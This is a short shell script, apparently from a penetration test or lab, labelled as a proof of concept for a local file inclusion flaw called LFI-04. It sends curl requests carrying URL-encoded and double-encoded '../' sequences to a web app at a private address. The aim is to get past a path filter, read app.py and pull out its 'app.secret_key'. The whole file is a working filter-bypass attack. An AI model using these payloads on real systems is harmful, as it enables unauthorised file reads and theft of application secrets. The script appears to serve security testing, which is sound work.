# POC 3: URL编码绕过尝试
# 漏洞编号: LFI-04
# 测试能否通过URL编码绕过过滤
echo "========== POC 3: URL编码绕过 =========="
echo ""
echo "尝试 %2e%2e%2f (URL编码的 ../) :"
curl -s "http://192.168.40.129:5000/page?name=%2e%2e%2fapp.py" | grep -oP "非法请求|app.secret_key"
echo ""
echo "尝试 %252e%252e%252f (双重URL编码):"
curl -s "http://192.168.40.129:5000/page?name=%252e%252e%252fapp.py" | grep -oP "非法请求|app.secret_key"
